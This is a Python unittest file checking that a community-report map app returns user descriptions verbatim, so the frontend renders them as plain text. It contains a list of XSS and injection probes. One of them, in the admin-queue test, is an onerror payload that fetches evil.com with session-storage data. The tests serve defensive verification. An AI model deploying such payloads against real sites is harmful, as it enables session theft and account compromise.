"""
XSS-safety tests for community-report round-trip and popup rendering.

Both the public walker map (RouteMap) and the moderator map (AdminPortal)
share one popup builder – ``frontend/src/mapPresentation.js::popup()`` –
which constructs DOM nodes with ``textContent`` / ``createTextNode`` and
never interpolates user text into an HTML string.

These backend tests prove the *server-side* half of the contract:
  • Markup-like characters in descriptions and categories are stored and
    returned **verbatim** – no silent stripping, escaping, or rewriting.
  • The frontend therefore receives the raw string and renders it safely
    via the shared DOM builder.
"""

import io
import json
import os
import unittest
from unittest.mock import MagicMock, patch

from src.api.server import SafeGuardRequestHandler
from src.models.community_report import IncidentCategory, ReviewStatus
from src.services.community_service import CommunityReportService
from src.storage.report_store import ReportStore


# A gallery of XSS probes that must survive the round-trip unchanged.
XSS_PAYLOADS = [
    '<script>alert("xss")</script>',
    '<img src=x onerror=alert(1)>',
    '<svg onload=alert(document.cookie)>',
    '"><iframe src=javascript:alert(1)>',
    "';DROP TABLE reports;--",
    '<div onmouseover="steal(sessionStorage.adminKey)">hover me</div>',
    "{{constructor.constructor('return this')()}}"
]


class TestPopupXssSafety(unittest.TestCase):
    """Verify that the report pipeline never alters markup-like text."""

    def setUp(self):
        self.store = ReportStore(persistence_file=None, seed_file=None)
        self.service = CommunityReportService(store=self.store)
        SafeGuardRequestHandler.report_service = self.service
        self._orig = os.environ.get("SAFEGUARD_ALLOW_INSECURE_ADMIN")
        os.environ["SAFEGUARD_ALLOW_INSECURE_ADMIN"] = "1"

    def tearDown(self):
        if self._orig is None:
            os.environ.pop("SAFEGUARD_ALLOW_INSECURE_ADMIN", None)
        else:
            os.environ["SAFEGUARD_ALLOW_INSECURE_ADMIN"] = self._orig

    # ── helpers ──────────────────────────────────────────────────────

    def _handler(self, method, path, body=None, headers=None):
        h = SafeGuardRequestHandler.__new__(SafeGuardRequestHandler)
        h.command = method
        h.path = path
        h.request_version = "HTTP/1.1"
        h.close_connection = False
        headers = headers or {}
        body_bytes = b""
        if body is not None:
            body_bytes = json.dumps(body).encode("utf-8")
            headers["Content-Length"] = str(len(body_bytes))
            headers["Content-Type"] = "application/json"
        h.headers = headers
        h.rfile = io.BytesIO(body_bytes)
        h.wfile = io.BytesIO()
        h.send_response = MagicMock()
        h.send_header = MagicMock()
        h.end_headers = MagicMock()
        return h

    def _submit_and_approve(self, description):
        """Submit a report with *description*, approve it, and return the
        JSON dict as the public /api/reports endpoint would serve it."""
        report, _ = self.service.submit_report({
            "description": description,
            "latitude": 12.9716,
            "longitude": 77.5946,
            "severity": 3,
        })
        self.service.update_review_status(report.report_id, "verified")
        return report

    # ── tests ────────────────────────────────────────────────────────

    def test_description_roundtrip_preserves_markup_characters(self):
        """XSS payloads in descriptions must survive the submit→list
        round-trip byte-for-byte so the frontend popup builder – which
        uses textContent / createTextNode – renders them as literal text."""
        for payload in XSS_PAYLOADS:
            with self.subTest(payload=payload):
                self._submit_and_approve(payload)

        # Fetch all approved reports via the public API
        handler = self._handler("GET", "/api/reports")
        handler.do_GET()
        handler.send_response.assert_called_with(200)
        res = json.loads(handler.wfile.getvalue().decode("utf-8"))

        returned_descriptions = {r["description"] for r in res["reports"]}
        for payload in XSS_PAYLOADS:
            self.assertIn(
                payload,
                returned_descriptions,
                f"Payload was stripped or altered: {payload!r}",
            )

    def test_single_xss_description_matches_exactly(self):
        """A single report with a <script> tag description must come back
        with the exact same string in the JSON response."""
        xss = '<script>alert(document.cookie)</script>'
        report = self._submit_and_approve(xss)

        handler = self._handler("GET", "/api/reports")
        handler.do_GET()
        res = json.loads(handler.wfile.getvalue().decode("utf-8"))

        match = [r for r in res["reports"] if r["report_id"] == report.report_id]
        self.assertEqual(len(match), 1)
        self.assertEqual(match[0]["description"], xss)

    def test_admin_queue_preserves_markup(self):
        """The moderator /api/admin/reports queue must also return the raw
        description unchanged so AdminPortal's popup() renders it safely."""
        xss = '<img src=x onerror="fetch(`https://evil.com?c=`+sessionStorage.key)">'
        report, _ = self.service.submit_report({
            "description": xss,
            "latitude": 28.6139,
            "longitude": 77.2090,
        })

        handler = self._handler("GET", "/api/admin/reports")
        handler.do_GET()
        handler.send_response.assert_called_with(200)
        res = json.loads(handler.wfile.getvalue().decode("utf-8"))

        match = [r for r in res["reports"] if r["report_id"] == report.report_id]
        self.assertEqual(len(match), 1)
        self.assertEqual(match[0]["description"], xss)

    def test_category_label_not_html_escaped(self):
        """Category labels (which also appear in popup headings) should
        pass through unaltered.  The popup builder sets them via
        ``heading.textContent = title`` which is inherently safe."""
        report, _ = self.service.submit_report({
            "description": "Normal description",
            "category": "poor_lighting",
            "latitude": 12.9716,
            "longitude": 77.5946,
        })
        self.service.update_review_status(report.report_id, "verified")

        handler = self._handler("GET", "/api/reports")
        handler.do_GET()
        res = json.loads(handler.wfile.getvalue().decode("utf-8"))

        match = [r for r in res["reports"] if r["report_id"] == report.report_id]
        self.assertEqual(len(match), 1)
        # The category value must be the enum value – never HTML-escaped
        self.assertEqual(match[0]["category"], "poor_lighting")
        # The human label must not contain HTML entities
        label = match[0].get("category_label", "")
        self.assertNotIn("&amp;", label)
        self.assertNotIn("&lt;", label)


if __name__ == "__main__":
    unittest.main()
